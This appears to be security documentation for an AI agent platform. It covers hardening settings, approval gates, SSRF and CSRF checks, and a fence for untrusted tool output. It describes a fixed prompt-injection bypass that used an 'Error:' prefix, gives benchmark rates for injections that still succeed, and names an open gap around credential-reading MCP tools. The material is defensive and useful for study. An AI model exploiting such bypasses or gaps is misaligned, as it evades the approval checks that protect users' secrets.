The reporting channels (GitHub's private form first, `admin@kazma.ai` as the backup), the response targets and the no-bounty statement are in root `SECURITY.md` and on [Vulnerability reporting](../security/vulnerability-reporting). The RFC 9116 contact file is `.well-known/security.txt`; there is no PGP key.

> **What enforces security at run time is in the code:** the approval gates (§7 of AGENTS.md), the commitment layer, the vault, SSRF/CSRF checks and the fence — each with its gate in `tests/`.

---

## 9. Hardening recommendations

1. **Always set `KAZMA_SECRET`** for non-localhost deployments. Generate with `openssl rand -hex 32`.
2. **Run stdio MCP servers in a sandbox.** The stdio transport has no auth; a server gets the allowlisted basics plus its own `env` (audit H-4), never Kazma's secrets, and runs with the Kazma process's rights.
3. **Prefer SSE MCP with bearer auth** for any remote MCP server.
4. **Sign all skills** (`kazma hub sign <path>`) and keep `KAZMA_SECRET` consistent across load — signature verification fails otherwise.
5. **Keep all three HITL execution paths + the registry active.** Do not pass `hitl_config=None` on a resumable production graph. Do not mint a second web gate from `execute()`.
6. **Do not set `allow_headless_danger=True` in production.** It's the test/dev escape hatch.
7. **Run as the non-root `kazma` user** in Docker (the Dockerfile already does this).
8. **Bind `127.0.0.1`** unless you have a reverse proxy + `KAZMA_SECRET` in place.
9. **With Spaces on, manage chat access through linked accounts. Otherwise, set each chat app's allowlist** — since 2026-11-11 a Telegram/Discord/Slack/WhatsApp bot with an empty allowlist is private: it answers only the owner's own account Kazma already knows (a private Telegram chat Kazma pages you in, or a `platform:id` entry of `KAZMA_GATEWAY_ADMINS`) and tells a refused sender in a direct message, at most once a day, that it is private. `KAZMA_GATEWAY_OPEN_TO_EVERYONE=1` brings back the old answer-anyone posture unless `KAZMA_GATEWAY_STRICT_ALLOWLIST=1` and is warned at every boot; leave it off. Before 2026-11-11 the adapters answered anyone unless `KAZMA_GATEWAY_STRICT_ALLOWLIST=1` was set.
10. **Leave `KAZMA_HITL_CANONICAL_FLOOR` unset** — the floor is on by default, and `0` would let the danger-tool approval list be narrowed below the canonical set.
11. **Set `KAZMA_TRUSTED_PROXIES`** when behind nginx/Caddy/Docker. Peer `127.0.0.1` is not a credential.
12. **A scraping proxy is asked for the address Kazma checked, never for a page's name.** Direct fetches pin the socket to that address (`PinHostAsyncTransport`); through a proxy the tunnel goes to it (`web_acquire/endpoint_transport.py`), so a name that resolves differently inside the proxy's network is never used. The proxy must allow tunnels (`CONNECT`) to ports 443 and 80. Web search is the one thing asked by name: its services are fixed (Bing, Wikipedia) or the SearXNG address you set, never an address from a page.
13. **If you connect MCP servers, approve each call or name the tool in `KAZMA_MCP_SAFE_ALLOWLIST`.** The server supplies the tool name. `get_file`, `read_env`, `get_ssh_key` and `list_env_vars` still classify `safe`, and that label does not skip the gate. `read_env` is the one to think about: `env` is deliberately absent from the `shell_exec` allowlist precisely so a single approval cannot become a credential dump. `KAZMA_PRODUCTION=1` does not allow these names.

---

## Default-deny, CSRF, SSRF (2026-08-29 / Wave 8)

These sit **beside** HITL, not inside it.

| Rule | Where |
|------|--------|
| Unclassified tool is gated | `requires_approval()` → `TOOL_TIERS` (deny wins) |
| Allowlisting a binary is not allowlisting what it runs | `shell_exec` `_EXEC_CAPABLE_ARGS` (`find -exec`, `git -c`, …) |
| Secret masking recurses | `settings.mask_deep()` — lists and JSON strings too |
| A password inside a URL is a secret | masked by value on every way out (`security/url_credentials.py`), whatever the setting is called; memory-backend URLs with a password go to the vault |
| A credential phrase is masked by the value's shape | English and Arabic, on error text, an approval, the log and a weekly summary. A plain word after "is", with no separator, stays. See [What Kazma masks](../security/safety-design.md#what-kazma-masks) |
| CSRF | `csrf.py`: non-GET `/api/*` mismatched Origin/Referer host → 403. Use `request.url.hostname` (Starlette has no `.host`) |
| `/health/details` is sensitive | L-1; `/health/live` and `/health/ready` stay public |
| SSRF pin-IP | `validate_url` returns public IPs; `PinHostAsyncTransport` when no proxy; `assert_peer_public` after each hop |
| Errors | API `safe_error` / `validation_error`; no internals in 4xx/5xx bodies |
| Fenced tool output | Fetched pages / search / MCP resources go through `fence_untrusted` — see [section 10](#10-the-prompt-fence--what-it-stops-measured) |
| OAuth sign-ins (GitHub, Google, Microsoft) | Each is one attempt, started by a POST from Kazma's page, bound to that browser by a cookie, kept ten minutes and used once at the callback (`kazma_core/security/oauth_attempts.py`, `kazma_ui/oauth_sign_in.py`) |
| No popup sign-in | Every sign-in runs in the same tab and the provider sends the browser back; every page sends `Cross-Origin-Opener-Policy: same-origin`, so no page shares a window opener with another site (`tests/test_no_popup_sign_in.py`) |

CI: `tests/test_audit_2026_08_29_regressions.py`, `tests/test_audit_wave8.py`, `test_every_registered_tool_has_a_tier`.

---

## 10. The prompt fence — what it stops, measured

Untrusted text — fetched web pages, search snippets, MCP tool results and
resource bodies — is wrapped before a model sees it. The production entry point
is `fence_untrusted(content, *, source, is_error=False)` in
`kazma_core/safety/prompt_fence.py`; `format_untrusted_block` is the inner
function it calls.

**Trust comes from the caller, never from the content.** `is_error=True` is how
a caller says "this string is my own failure message, not third-party text", and
it is the only way to skip the fence. This is not a style preference: the flag
replaced a check that sniffed `content.startswith("Error:")`, and because every
caller forwards attacker-controlled text, an attacker who began a payload with
those six characters had it delivered to the model unfenced. A trust decision
read out of the content is a trust decision the attacker writes.

A fencing failure also fails **closed** — if the fence raises, the caller gets a
placeholder naming the source and the number of characters withheld, not the raw
text.

Document text is fenced by the documents platform itself, with
`format_untrusted_block` (sources `document`, `document_attachment` and
`document_knowledge`); see [Document security](../security/document-security).

### What it is measured to do

| | attack success | acted on the payload |
|---|---|---|
| undefended | 18.1% | 24.1% |
| spotlighting (4-character delimiter, from the literature) | 11.6% | 18.6% |
| **Kazma's fence** | **10.4%** | **14.8%** |

996 runs per condition on [AgentDojo](https://agentdojo.spylab.ai), a public
benchmark Kazma did not write, every condition measured four times. The fence
beats no-defense decisively (p < 0.001) and **cannot be told apart from a
four-character delimiter** (p = 0.39).

Both halves of that matter. Fencing untrusted tool output works. It is also not
where Kazma's advantage lies, and the page below says so rather than leaving you
to discover it.

### Before you rely on it

- [Prompt injection: the numbers](https://github.com/KazmaAI/kazma/blob/main/docs/INJECTION.md)
  — the full measurement, the payloads that still land, and the reproduction you
  can run for free with no API key.
- [Threat model](https://github.com/KazmaAI/kazma/blob/main/docs/THREAT_MODEL.md)
  — what each boundary stops and, stated plainly, what it does not. Approval is
  consent, not containment.
- [Known gaps](https://github.com/KazmaAI/kazma/blob/main/docs/KNOWN_GAPS.md)
  — open weaknesses, dated. Including one that affects **this** page's
  defaults: an MCP server's own tool name still classifies `read_env` as
  safe, and that label is not an approval. The call runs when you approve
  it (a standing approval you gave counts), or when that name is on
  `KAZMA_MCP_SAFE_ALLOWLIST`. Production mode does not close it.

The fence reduces attack success. It does not eliminate it, and no honest number
here will ever be 0%.

---

## Documentation Audit Notes

- **Class name:** swarm safety is `SafetyMiddleware`, not `SafetyGate`/`SafetyChecker`.
- **Approve endpoint:** `routes_direct/misc.py` `approve_tool`, not `app.py`.
- **Do not pin line numbers.** `tool_worker_node` is `graph_tool_worker.py`; SSE SoT is the app.py recompile, not `get_streaming_graph()` (that path is checkpointer-less `auto_deny`).
- **FanOut, not Telegram-only.** Multiple platforms → `FanOutBusAdapter`; the first valid approval or denial settles the shared request.
- **`_EXTENDED_DANGER` is CANONICAL**, not a longer private list. MCP `classify_mcp_tool` remains pattern-based (unknown → danger).
- **"Trust tiers" do not exist** as a product feature — only the hub's boolean `certified` flag and an MCP server's `trust` setting. `trust: trusted` changes nothing in the chat while approvals are on; it counts in the executor's second check, for ordinary reads, and in production only with `KAZMA_MCP_TRUSTED_IN_PROD=1` ([Skills, MCP & Tools](skills-mcp-and-tools)).
- **MCP stdio has no auth.** Sandbox accordingly.
- Binding audit: [`AUDIT_DEEP_2026-09-01_EXEC.md`](https://github.com/KazmaAI/kazma/blob/main/docs/audits/AUDIT_DEEP_2026-09-01_EXEC.md).
